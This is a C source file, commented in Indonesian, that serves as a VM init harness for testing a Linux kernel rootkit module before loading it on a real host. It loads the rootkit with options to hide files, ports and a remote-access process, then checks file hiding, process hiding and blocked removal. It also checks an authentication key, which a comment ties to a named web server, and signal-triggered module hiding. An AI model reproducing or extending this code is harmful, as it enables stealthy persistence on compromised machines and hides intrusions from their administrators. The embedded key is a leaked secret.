/*
 * init.c — init minimal untuk TES VM rootkit (qemu -kernel/-initrd, rdinit=/init).
 *
 * Tujuan: membuktikan rkit4x.ko AMAN dimuat di kernel identik dengan host
 * (4.18 el8) TANPA menyentuh host. Kalau module bikin panic, yang mati
 * hanya VM ini.
 *
 * Fakta desain protect_418.c (diverifikasi dari source + bukti VM run 1):
 *   - blokir = argumen path diganti pointer kernel "" -> strncpy_from_user
 *     gagal -> errno EFAULT (14) (stealth), BUKAN EPERM/ENOENT
 *   - mkdir TIDAK di-hook -> /.rtkit bisa dibuat siapa pun
 *   - open/unlink/chdir/rename di-hook -> tanpa auth: operasi gagal EFAULT
 *     padahal target ada -> itulah pembeda yang dipakai tes ini
 *
 * Urutan tes (output ke console serial):
 *   1. finit_module /mod.ko hide=".rtkit,rkit4x.ko,gs,tailscaled"
 *      hideport="10000,20000" guardcomm="gs"
 *      -> load sukses? (param = PERSIS yang dipakai di host)
 *   2. baca /dev/kmsg (pesan l4x)      -> init module jalan?
 *   3. mkdir /.rtkit                    -> sukses (tak di-hook)
 *   4. open /.rtkit/f O_CREAT TANPA auth-> EFAULT = DIBLOKIR (dir ada!)
 *   5. chdir /.rtkit TANPA auth         -> EFAULT = DIBLOKIR
 *   5b.getdents: hide nama bekerja?     -> ".rtkit" & "rkit4x.ko" tak terlihat
 *   5c.gate modhide TANPA auth           -> modul tetap terlihat (bukan owner)
 *   5d.gate rmmod TANPA auth             -> ENOENT (stealth)
 *   5e.gate guard TANPA auth             -> kill anak comm "gs" ditelan, anak
 *                                           hidup; /proc anak juga tersembunyi
 *   6. auth: tulis "key <hex32>" /proc/rkitp
 *   7. open /.rtkit/f O_CREAT DENGAN auth -> fd>=0 = LOLOS
 *   8. unlink /.rtkit/f DENGAN auth      -> rc=0 = LOLOS (file terhapus)
 *   8b.guard DENGAN auth                 -> owner bisa kill anak "gs"
 *   9. kill -s 64 1 (modhide)           -> hilang dari /proc/modules
 *  10. kill -s 62 1 (modshow)           -> muncul lagi
 *  11. delete_module rkit4x             -> rmmod bersih
 *  12. VMTEST_RESULT=PASS/FAIL lalu poweroff VM
 *
 * Build: gcc -static -o init init.c
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <string.h>
#include <sys/mount.h>
#include <sys/prctl.h>
#include <sys/reboot.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <unistd.h>

#define KEY "key cb4b8e20a60d37642b4a1b77d8efac8e"  /* key mesin web.theconference.id */

static int g_fail;

static void wfile(const char *p, const char *s)
{
	int f = open(p, O_WRONLY);

	if (f >= 0) {
		(void)!write(f, s, strlen(s));
		close(f);
	}
}

static int rfile(const char *p, char *b, int n)
{
	int f = open(p, O_RDONLY), r;

	if (f < 0)
		return -1;
	r = read(f, b, n - 1);
	close(f);
	if (r < 0)
		r = 0;
	b[r] = '\0';
	return r;
}

/* 1 = nama terlihat di listing, 0 = tersembunyi, -1 = dir tak terbuka */
static int dir_has(const char *dir, const char *name)
{
	DIR *d = opendir(dir);
	struct dirent *e;
	int found = -1;

	if (!d)
		return -1;
	found = 0;
	while ((e = readdir(d))) {
		if (!strcmp(e->d_name, name)) {
			found = 1;
			break;
		}
	}
	closedir(d);
	return found;
}

static void check(const char *name, int ok)
{
	printf("CHECK %-30s %s\n", name, ok ? "OK" : "FAIL");
	if (!ok)
		g_fail++;
}

static void dump_kmsg(void)
{
	char b[4096];
	int f = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
	int n;

	if (f < 0) {
		printf("kmsg: tak terbuka\n");
		return;
	}
	while ((n = read(f, b, sizeof(b) - 1)) > 0) {
		b[n] = '\0';
		if (strstr(b, "l4x") || strstr(b, "rkit") || strstr(b, "pc:") ||
		    strstr(b, "sys_call"))
			printf("KMSG %s", b);
	}
	close(f);
}

int main(void)
{
	char buf[8192];
	long rc;
	int fd, e, st;
	pid_t cpid, w;
	char pstr[16];

	setvbuf(stdout, NULL, _IONBF, 0);

	/* lingkungan minimal */
	mount("devtmpfs", "/dev", "devtmpfs", 0, NULL);
	mount("proc", "/proc", "proc", 0, NULL);
	mount("sysfs", "/sys", "sysfs", 0, NULL);

	rfile("/proc/sys/kernel/osrelease", buf, sizeof(buf));
	printf("VMTEST_START kernel=%s", buf);

	/* 1. load module (nama netral: rkit4x.ko tersembunyi dari getdents
	 *     di host — lihat catatan di run_vmtest.sh) */
	fd = open("/mod.ko", O_RDONLY);
	if (fd < 0) {
		printf("FATAL: /mod.ko tak ada di initramfs\n");
		g_fail++;
		goto out;
	}
	errno = 0;
	rc = syscall(__NR_finit_module, fd,
		     "hide=.rtkit,rkit4x.ko,gs,tailscaled "
		     "hideport=10000,20000 guardcomm=gs", 0);
	e = errno;
	close(fd);
	printf("LOAD rc=%ld errno=%d (%s)\n", rc, e, rc ? strerror(e) : "ok");
	check("load_module", rc == 0);
	if (rc != 0)
		goto out;

	/* 2. pesan init module + visibilitas awal */
	dump_kmsg();
	rfile("/proc/modules", buf, sizeof(buf));
	check("visible_in_proc_modules", strstr(buf, "rkit4x") != NULL);

	/* 3. mkdir /.rtkit — tak di-hook, harus sukses */
	errno = 0;
	rc = mkdir("/.rtkit", 0700);
	printf("MKDIR rc=%ld errno=%d\n", rc, rc ? errno : 0);
	check("mkdir_rtkit", rc == 0);

	/* 4. open O_CREAT TANPA auth — dir ADA, jadi kalau lolos pasti fd>=0;
	 *    ENOENT = path diganti "" oleh hook = DIBLOKIR */
	errno = 0;
	fd = open("/.rtkit/f", O_CREAT | O_WRONLY, 0600);
	e = errno;
	printf("OPEN_noauth fd=%d errno=%d\n", fd, e);
	check("block_open_noauth", fd < 0 && (e == EFAULT || e == ENOENT));
	if (fd >= 0)
		close(fd);

	/* 5. chdir TANPA auth — dir ADA; ENOENT = DIBLOKIR */
	errno = 0;
	rc = chdir("/.rtkit");
	e = errno;
	printf("CHDIR_noauth rc=%ld errno=%d\n", rc, e);
	check("block_chdir_noauth", rc < 0 && (e == EFAULT || e == ENOENT));
	if (rc == 0)
		chdir("/");

	/* 5b. getdents — hide nama (tanpa auth, path /testdir tak terlindungi) */
	mkdir("/testdir", 0700);
	fd = creat("/testdir/rkit4x.ko", 0600);
	if (fd >= 0)
		close(fd);
	fd = creat("/testdir/other.txt", 0600);
	if (fd >= 0)
		close(fd);
	{
		int a = dir_has("/testdir", "rkit4x.ko");
		int b = dir_has("/testdir", "other.txt");
		int c = dir_has("/", ".rtkit");

		printf("GETDENTS ko=%d other=%d rtkit=%d (1=lihat,0=sembunyi)\n",
		       a, b, c);
		check("getdents_hide_ko", a == 0);
		check("getdents_show_other", b == 1);
		check("getdents_hide_rtkit", c == 0);
	}

	/* 5c. GATE tanpa auth: kill -s 64 diabaikan (bukan owner) ->
	 *     modul HARUS masih terlihat; kill diteruskan ke init (rc=0) */
	errno = 0;
	rc = kill(1, 64);
	printf("GATE_MODHIDE noauth rc=%ld\n", rc);
	rfile("/proc/modules", buf, sizeof(buf));
	check("gate_modhide_noauth",
	      rc == 0 && strstr(buf, "rkit4x") != NULL);

	/* 5d. GATE rmmod tanpa auth: delete_module rkit4x -> ENOENT (stealth) */
	errno = 0;
	rc = syscall(__NR_delete_module, "rkit4x", 0);
	e = errno;
	printf("GATE_RMMOD noauth rc=%ld errno=%d\n", rc, e);
	check("gate_rmmod_noauth", rc < 0 && e == ENOENT);

	/* 5e. GATE guard: anak comm "gs" tak bisa di-kill tanpa key */
	cpid = fork();
	if (cpid == 0) {
		prctl(PR_SET_NAME, "gs", 0, 0, 0);
		for (;;)
			pause();
	}
	usleep(300000);                     /* tunggu anak jalan + prctl */
	errno = 0;
	rc = kill(cpid, SIGTERM);
	printf("GATE_GUARD noauth rc=%ld pid=%d\n", rc, (int)cpid);
	check("gate_guard_noauth", rc == 0);
	usleep(300000);                     /* ruang utk kill sempat diproses */
	w = waitpid(cpid, &st, WNOHANG);
	check("gate_guard_alive", w == 0);
	snprintf(pstr, sizeof(pstr), "%d", (int)cpid);
	printf("GETDENTS proc pid=%s -> %d (0=sembunyi)\n", pstr,
	       dir_has("/proc", pstr));
	check("getdents_hide_proc_gs", dir_has("/proc", pstr) == 0);

	/* 6. auth */
	wfile("/proc/rkitp", KEY);

	/* 7. open O_CREAT DENGAN auth -> LOLOS (fd >= 0) */
	errno = 0;
	fd = open("/.rtkit/f", O_CREAT | O_WRONLY, 0600);
	e = errno;
	printf("OPEN_auth fd=%d errno=%d\n", fd, e);
	check("pass_open_auth", fd >= 0);

	/* 8. unlink DENGAN auth -> rc=0 (file dibuat di langkah 7) */
	if (fd >= 0)
		close(fd);
	errno = 0;
	rc = unlink("/.rtkit/f");
	e = errno;
	printf("UNLINK_auth rc=%ld errno=%d\n", rc, e);
	check("pass_unlink_auth", rc == 0);

	/* 8b. guard SETELAH auth: owner boleh kill anak "gs" */
	errno = 0;
	rc = kill(cpid, SIGTERM);
	printf("GUARD_auth kill rc=%ld\n", rc);
	w = waitpid(cpid, &st, 0);          /* blocking: harus mati */
	check("owner_guard_kill", rc == 0 && w == cpid);

	/* 9. modhide: kill -s 64 1 -> hilang dari /proc/modules */
	rc = kill(1, 64);
	printf("MODHIDE kill rc=%ld\n", rc);
	rfile("/proc/modules", buf, sizeof(buf));
	check("hide_module", strstr(buf, "rkit4x") == NULL);

	/* 10. modshow: kill -s 62 1 -> muncul lagi */
	rc = kill(1, 62);
	printf("MODSHOW kill rc=%ld\n", rc);
	rfile("/proc/modules", buf, sizeof(buf));
	check("show_module", strstr(buf, "rkit4x") != NULL);

	/* 11. rmmod bersih — gate owner: panggilan PERTAMA mengembalikan
	 *     EBUSY (wrapper melepas hook delete_module dulu supaya tak ada
	 *     kode modul yang dijalankan sesudah orig membebaskan modul),
	 *     panggilan ULANG masuk jalur original -> rc=0 */
	errno = 0;
	rc = syscall(__NR_delete_module, "rkit4x", 0);
	e = errno;
	printf("RMMOD1 rc=%ld errno=%d (%s)\n", rc, e, rc ? strerror(e) : "ok");
	if (rc < 0 && e == EBUSY) {
		errno = 0;
		rc = syscall(__NR_delete_module, "rkit4x", 0);
		e = errno;
	}
	printf("RMMOD rc=%ld errno=%d (%s)\n", rc, e, rc ? strerror(e) : "ok");
	check("rmmod_clean", rc == 0);

out:
	printf("VMTEST_RESULT=%s fail=%d\n", g_fail ? "FAIL" : "PASS", g_fail);
	sync();
	reboot(RB_POWER_OFF);
	for (;;)
		pause();
}
